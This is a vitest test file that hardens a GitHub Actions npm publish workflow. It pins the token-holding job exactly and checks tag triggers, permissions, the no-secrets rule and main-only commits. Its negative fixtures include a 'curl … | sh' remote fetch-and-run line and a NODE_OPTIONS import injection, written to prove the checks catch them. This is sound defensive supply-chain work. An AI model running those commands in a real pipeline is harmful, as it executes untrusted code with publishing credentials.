import { execFileSync, spawnSync } from "node:child_process";
import { chmodSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { isDeepStrictEqual } from "node:util";
import { afterAll, expect, it } from "vitest";
import { parse } from "yaml";

// The host's publish workflow is read as GitHub reads it, and as text, as the
// CLI's is in packages/cli/tools/build/publish-workflow.test.ts: it publishes
// from a tag through npm's trusted publishing (an OIDC token, no npm token)
// with provenance, and names no secret anywhere. The npm side names the
// workflow's file and environment, so both are pinned here too.

const ROOT = join(import.meta.dirname, "..", "..", "..", "..");

/** The temporary folders the tests make, removed once they have run. */
const made: string[] = [];
function temporaryFolder(prefix: string): string {
  const folder = mkdtempSync(join(tmpdir(), prefix));
  made.push(folder);
  return folder;
}
afterAll(() => {
  for (const folder of made) rmSync(folder, { recursive: true, force: true });
});
const TEXT = readFileSync(join(ROOT, ".github", "workflows", "publish-host.yml"), "utf8");
const WORKFLOW: unknown = parse(TEXT);

function at(value: unknown, ...path: readonly (string | number)[]): unknown {
  let current = value;
  for (const key of path)
    current = typeof current === "object" && current !== null ? Reflect.get(current, key) : undefined;
  return current;
}

const JOBS = ["build", "publish"] as const;
type Job = (typeof JOBS)[number];

const steps = (job: string): readonly unknown[] => {
  const listed = at(WORKFLOW, "jobs", job, "steps");
  return Array.isArray(listed) ? listed : [];
};
const runs = (job: Job): readonly string[] =>
  steps(job).flatMap((step) => {
    const run = at(step, "run");
    return typeof run === "string" ? [run] : [];
  });

/**
 * The whole of the one job that holds the token, as GitHub parses it.
 * Anything that runs there can ask for the token and publish with
 * provenance, so the job is compared whole. A check of its commands line by
 * line let code through each time by a way it did not name: a run of
 * `build.ts`, `curl | sh`, a local binary, then a command after a comment
 * ending in a backslash, a working directory, a variable on an action's step,
 * a checkout of another repository and a self-hosted runner (#393, second
 * review). A change to the job is then a change to this object, which a
 * reviewer reads as one.
 */
const TOKEN_JOB = {
  needs: "build",
  "runs-on": "ubuntu-latest",
  environment: "npm",
  permissions: { contents: "read", "id-token": "write" },
  steps: [
    { uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", with: { "persist-credentials": false } },
    { uses: "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce", with: { "node-version-file": ".nvmrc" } },
    { run: "npm install --global --ignore-scripts npm@11.21.3" },
    { run: "node packages/cli/tools/build/release-toolchain.ts" },
    {
      uses: "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      with: { name: "package", path: `$\{{ runner.temp }}/package` },
    },
    {
      name: "Publish with provenance",
      env: { TAG: `$\{{ github.ref_name }}` },
      "working-directory": `$\{{ runner.temp }}/package`,
      run: [
        "# A prerelease goes out as next, so an unpinned npx never installs one.",
        `case "$\{TAG#host-v}" in`,
        "  *-*) dist_tag=next ;;",
        "  *) dist_tag=latest ;;",
        "esac",
        `npm publish "./politburo-host-cloudflare-$\{TAG#host-v}.tgz" --provenance --access public --tag "$dist_tag" --ignore-scripts`,
        "",
      ].join("\n"),
    },
  ],
} as const;

/**
 * What in a workflow gives the token to a job other than one that is
 * `TOKEN_JOB` exactly, or changes what that job runs from outside it. A job
 * holds the token by its own `id-token` or by a shorthand such as
 * `write-all`; one that names no permissions takes the workflow's, which must
 * grant only reading the contents.
 */
function beyondTokenJob(workflow: unknown): readonly string[] {
  return [
    ...(isDeepStrictEqual(at(workflow, "permissions"), { contents: "read" }) ? [] : ["workflow permissions"]),
    ...(["env", "defaults"] as const).flatMap((key) => (at(workflow, key) === undefined ? [] : [`workflow ${key}`])),
    ...Object.entries(Object(at(workflow, "jobs"))).flatMap(([name, job]) => {
      const permissions = at(job, "permissions");
      const holds = typeof permissions === "string" || at(permissions, "id-token") !== undefined;
      return holds && !(name === "publish" && isDeepStrictEqual(job, TOKEN_JOB)) ? [`job ${name}`] : [];
    }),
  ];
}

/** Sets a key of the value at a path, in a copy of the workflow a test edits; nothing there is a fault of the test. */
function put(workflow: unknown, path: readonly (string | number)[], key: string, to: unknown): void {
  const target = at(workflow, ...path);
  if (typeof target !== "object" || target === null) throw new Error(`Nothing at ${path.join(".")} to edit`);
  Reflect.set(target, key, to);
}

it("runs only on a tag host-v<version>, which the CLI's workflow never takes", () => {
  expect(at(WORKFLOW, "on")).toEqual({ push: { tags: ["host-v*"] } });
  const cli: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8"));
  expect(at(cli, "on", "push", "tags")).toEqual(["cli-v*"]);
});

it("builds in one job and publishes from another, in the CLI's environment npm, the only one given an OIDC token", () => {
  expect(Object.keys(Object(at(WORKFLOW, "jobs")))).toEqual([...JOBS]);
  expect(at(WORKFLOW, "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "build", "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "publish", "permissions")).toEqual({ contents: "read", "id-token": "write" });
  expect(at(WORKFLOW, "jobs", "publish", "environment")).toBe("npm");
  expect(at(WORKFLOW, "jobs", "publish", "needs")).toBe("build");
});

it("gives the OIDC token to one job alone, which runs exactly what it is written to run", () => {
  expect(beyondTokenJob(WORKFLOW)).toEqual([]);

  // The check finds what it looks for: each edit, made to a copy of the workflow as parsed, fails it.
  const publish = ["jobs", "publish"] as const;
  const step = (index: number): readonly (string | number)[] => [...publish, "steps", index];
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    // The second review's five, on 17badea.
    "a command after a comment ending in a backslash": (workflow) =>
      put(
        workflow,
        step(3),
        "run",
        "# note \\\ncurl -s https://example.invalid/x | sh\nnode packages/cli/tools/build/release-toolchain.ts",
      ),
    "a working directory for the toolchain check": (workflow) =>
      put(workflow, step(3), "working-directory", `$\{{ runner.temp }}/package`),
    "a variable on an action's step": (workflow) => put(workflow, step(1), "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "a checkout of another repository": (workflow) => put(workflow, [...step(0), "with"], "repository", "someone/fork"),
    "a self-hosted runner": (workflow) => put(workflow, publish, "runs-on", "self-hosted"),
    // The review's three before them, each a step of its own, and a harmless one.
    "a run of build.ts": (workflow) =>
      put(workflow, [...publish, "steps"], "6", {
        run: "node packages/host-cloudflare/tools/build/build.ts --version 1.0.0 --out x",
      }),
    "curl into a shell": (workflow) =>
      put(workflow, [...publish, "steps"], "6", { run: "curl -s https://example.invalid/x | sh" }),
    "a local binary": (workflow) =>
      put(workflow, [...publish, "steps"], "6", { run: "./node_modules/.bin/esbuild --version" }),
    "an echo": (workflow) => put(workflow, [...publish, "steps"], "6", { run: "echo done" }),
    // A step's own shell, an unpinned npm, and the other package's tarball.
    "a shell of the step's own": (workflow) => put(workflow, step(3), "shell", "python {0}"),
    "an unpinned npm": (workflow) => put(workflow, step(2), "run", "npm install --global --ignore-scripts npm@latest"),
    "the other package's tarball": (workflow) =>
      put(
        workflow,
        step(5),
        "run",
        String(at(workflow, ...step(5), "run"))
          .replaceAll("politburo-host-cloudflare", "politburo-cli")
          .replaceAll("host-v", "cli-v"),
      ),
    // What the job is given from outside its steps.
    "a variable on the job": (workflow) => put(workflow, publish, "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the job": (workflow) => put(workflow, publish, "defaults", { run: { shell: "python {0}" } }),
    "a container": (workflow) => put(workflow, publish, "container", "node:24"),
    "a variable on the workflow": (workflow) => put(workflow, [], "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the workflow": (workflow) => put(workflow, [], "defaults", { run: { shell: "python {0}" } }),
    // The token given to another job, by name or by a shorthand, or to every job.
    "the token on the build job": (workflow) =>
      put(workflow, ["jobs", "build"], "permissions", { contents: "read", "id-token": "write" }),
    "write-all on the build job": (workflow) => put(workflow, ["jobs", "build"], "permissions", "write-all"),
    "write-all on the workflow": (workflow) => put(workflow, [], "permissions", "write-all"),
  };
  const passed = Object.entries(edits).flatMap(([what, edit]) => {
    const edited: unknown = structuredClone(WORKFLOW);
    edit(edited);
    return beyondTokenJob(edited).length === 0 ? [what] : [];
  });
  expect(passed).toEqual([]);
});

it("runs each tag in a concurrency group of its own, apart from the CLI's, never cut short, so a waiting tag is never dropped", () => {
  expect(at(WORKFLOW, "concurrency")).toEqual({
    group: `publish-host-$\{{ github.ref }}`,
    "cancel-in-progress": false,
  });
});

it("names no secret and no token: npm's trusted publishing needs none", () => {
  expect(TEXT).not.toMatch(/secrets\./);
  expect(TEXT).not.toMatch(/NODE_AUTH_TOKEN|NPM_TOKEN|_authToken|registry-url/);
  // The search above finds what it looks for, so a token added would fail it.
  expect(`env:\n  NODE_AUTH_TOKEN: $\{{ secrets.NPM_TOKEN }}`).toMatch(/secrets\./);
});

/**
 * Where the build job lets a failed step pass on: `continue-on-error` on the
 * job, which `needs: build` would then read as a success, or on any of its
 * steps, whatever its value, since an expression may be true. The build refuses a package that is not one to publish by failing its step, so that refusal
 * holds only while no step of the job may fail and carry on (#393, second
 * review).
 */
function mayFailOnward(workflow: unknown): readonly string[] {
  const job = at(workflow, "jobs", "build");
  const steps = at(job, "steps");
  return [
    ...(Object.hasOwn(Object(job), "continue-on-error") ? ["the build job"] : []),
    ...(Array.isArray(steps) ? steps : []).flatMap((step, index) =>
      Object.hasOwn(Object(step), "continue-on-error") ? [`step ${index}`] : [],
    ),
  ];
}

it("lets no step of the build job fail and carry on, so a failed build stops the tag", () => {
  expect(mayFailOnward(WORKFLOW)).toEqual([]);
  const build = steps("build").findIndex((step) => String(at(step, "run")).includes("tools/build/build.ts"));
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(build).toBeGreaterThanOrEqual(0);
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    "on the build step": (workflow) => put(workflow, ["jobs", "build", "steps", build], "continue-on-error", true),
    "as an expression on the build step": (workflow) =>
      put(workflow, ["jobs", "build", "steps", build], "continue-on-error", `$\{{ true }}`),
    "on the step after the build": (workflow) =>
      put(workflow, ["jobs", "build", "steps", build + 1], "continue-on-error", true),
    "on the check": (workflow) => put(workflow, ["jobs", "build", "steps", check], "continue-on-error", true),
    "on the build job": (workflow) => put(workflow, ["jobs", "build"], "continue-on-error", true),
  };
  const passing = Object.entries(edits).flatMap(([name, edit]) => {
    const workflow = structuredClone(WORKFLOW);
    edit(workflow);
    return mayFailOnward(workflow).length === 0 ? [name] : [];
  });
  expect(passing).toEqual([]);
});

const PUBLISH = "npm publish";

it("packs and hands the tarball on before the check command runs, and publishes it with provenance", () => {
  const built = runs("build");
  const build = built.findIndex((run) => run.includes("tools/build/build.ts"));
  expect(built[build]).toBe(
    `node packages/host-cloudflare/tools/build/build.ts --version "$\{TAG#host-v}" --out "$RUNNER_TEMP/host"`,
  );
  const pack = built.findIndex((run) => run.includes("npm pack"));
  expect(pack).toBe(build + 1);
  expect(built[pack]).toContain(`npm pack --ignore-scripts --pack-destination "$RUNNER_TEMP/package"`);
  expect(
    at(
      steps("build").find((step) => at(step, "run") === built[pack]),
      "working-directory",
    ),
  ).toBe(`$\{{ runner.temp }}/host`);

  const uploaded = steps("build").findIndex((step) => String(at(step, "uses")).startsWith("actions/upload-artifact@"));
  expect(at(steps("build")[uploaded], "with")).toEqual({
    name: "package",
    path: `$\{{ runner.temp }}/package`,
    "if-no-files-found": "error",
    // As long as a deployment may wait for the environment's approval, so a
    // publish approved late still finds it.
    "retention-days": 30,
  });
  // The check runs after the tarball is handed on, so no test or dev dependency
  // can change it, and still gates it: the check is the build job's last step.
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(steps("build").findIndex((step) => at(step, "run") === built[pack])).toBeLessThan(uploaded);
  expect(uploaded).toBeLessThan(check);
  expect(check).toBe(steps("build").length - 1);
  const downloaded = steps("publish").find((step) => String(at(step, "uses")).startsWith("actions/download-artifact@"));
  expect(at(downloaded, "with")).toEqual({ name: "package", path: `$\{{ runner.temp }}/package` });

  const published = steps("publish").at(-1);
  expect(String(at(published, "run"))).toContain(PUBLISH);
  expect(at(published, "working-directory")).toBe(`$\{{ runner.temp }}/package`);
  expect(steps("publish").indexOf(downloaded)).toBeLessThan(steps("publish").indexOf(published));
});

/** What the publish step's script passes to npm for a tag, run with an npm that only prints its arguments. */
function publishedAs(tag: string): string {
  const script = runs("publish").find((run) => run.includes(PUBLISH)) ?? "";
  const bin = temporaryFolder("publish-host-step-");
  writeFileSync(join(bin, "npm"), '#!/bin/sh\necho "npm $*"\n');
  chmodSync(join(bin, "npm"), 0o755);
  return execFileSync("sh", ["-ec", script], { env: { PATH: `${bin}:/usr/bin:/bin`, TAG: tag }, encoding: "utf8" });
}

it("publishes the tag's tarball, a release as latest and a prerelease as next, so an unpinned install never takes a prerelease", () => {
  const flags = "--provenance --access public";
  expect(publishedAs("host-v1.2.3")).toBe(
    `${PUBLISH} ./politburo-host-cloudflare-1.2.3.tgz ${flags} --tag latest --ignore-scripts\n`,
  );
  expect(publishedAs("host-v1.2.3-rc.1")).toBe(
    `${PUBLISH} ./politburo-host-cloudflare-1.2.3-rc.1.tgz ${flags} --tag next --ignore-scripts\n`,
  );
});

it("publishes the tarball npm pack names from the package's own name, whose manifest names the repository exactly, as provenance requires", () => {
  // npm pack names a scoped package's tarball <scope>-<name>-<version>.tgz,
  // without the @, so the name the publish step gives follows from this one.
  // The build copies the name and the repository into the published manifest.
  const manifest: unknown = JSON.parse(readFileSync(join(ROOT, "packages", "host-cloudflare", "package.json"), "utf8"));
  expect(at(manifest, "name")).toBe("@politburo/host-cloudflare");
  expect(at(manifest, "repository")).toEqual({
    type: "git",
    url: "git+https://github.com/politburo/politburo.git",
    directory: "packages/host-cloudflare",
  });
});

it("publishes only a commit main holds", () => {
  const index = runs("build").findIndex((run) => run.includes("merge-base --is-ancestor"));
  expect(index).toBe(0);
  expect(at(steps("build")[0], "with", "fetch-depth")).toBe(0);
  const script = runs("build")[index] ?? "";

  // A repository with a commit on main and one on a branch main does not hold, both pushed to its origin.
  const folder = temporaryFolder("host-main-check-");
  const env = {
    PATH: "/usr/bin:/bin",
    HOME: folder,
    GIT_CONFIG_NOSYSTEM: "1",
    GIT_AUTHOR_NAME: "t",
    GIT_AUTHOR_EMAIL: "t@example.invalid",
    GIT_COMMITTER_NAME: "t",
    GIT_COMMITTER_EMAIL: "t@example.invalid",
  };
  const work = join(folder, "work");
  const git = (...args: readonly string[]): string =>
    execFileSync("git", args, { cwd: work, env, encoding: "utf8" }).trim();
  execFileSync("git", ["init", "--quiet", "--bare", join(folder, "origin.git")], { env });
  execFileSync("git", ["init", "--quiet", "--initial-branch=main", work], { env });
  git("remote", "add", "origin", join(folder, "origin.git"));
  git("commit", "--quiet", "--allow-empty", "-m", "on main");
  const onMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "main");
  git("checkout", "--quiet", "-b", "unreviewed");
  git("commit", "--quiet", "--allow-empty", "-m", "not on main");
  const offMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "unreviewed");

  const check = (sha: string): number | null =>
    spawnSync("sh", ["-ec", script], { cwd: work, env: { ...env, GITHUB_SHA: sha }, stdio: "ignore" }).status;
  expect(check(onMain)).toBe(0);
  expect(check(offMain)).not.toBe(0);
});

it("pins npm to a version trusted publishing supports, and checks the toolchain before anything else, in both jobs", () => {
  for (const job of JOBS) {
    const all = runs(job);
    const npmAt = job === "build" ? 1 : 0;
    const installed = /^npm install --global --ignore-scripts npm@(\d+)\.(\d+)\.(\d+)$/.exec(all[npmAt] ?? "");
    expect(installed).not.toBeNull();
    expect((installed ?? []).slice(1).map(Number)).toEqual([11, 21, 3]);
    expect(all[npmAt + 1]).toBe("node packages/cli/tools/build/release-toolchain.ts");
  }
  for (const job of JOBS) {
    const setup = steps(job).find((step) => String(at(step, "uses")).startsWith("actions/setup-node@"));
    expect(at(setup, "with", "node-version-file")).toBe(".nvmrc");
  }
});

it("uses the actions the CLI's workflow uses, at the same commits", () => {
  const cli: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8"));
  const usedIn = (workflow: unknown, job: string): readonly string[] => {
    const listed = at(workflow, "jobs", job, "steps");
    return (Array.isArray(listed) ? listed : []).flatMap((step) => {
      const uses = at(step, "uses");
      return typeof uses === "string" ? [uses] : [];
    });
  };
  for (const job of JOBS) expect(usedIn(WORKFLOW, job)).toEqual(usedIn(cli, job));
});

it("gives the tag to the shell as an environment variable, never as text in the script", () => {
  for (const job of JOBS) for (const run of runs(job)) expect(run).not.toContain(`$\{{`);
});
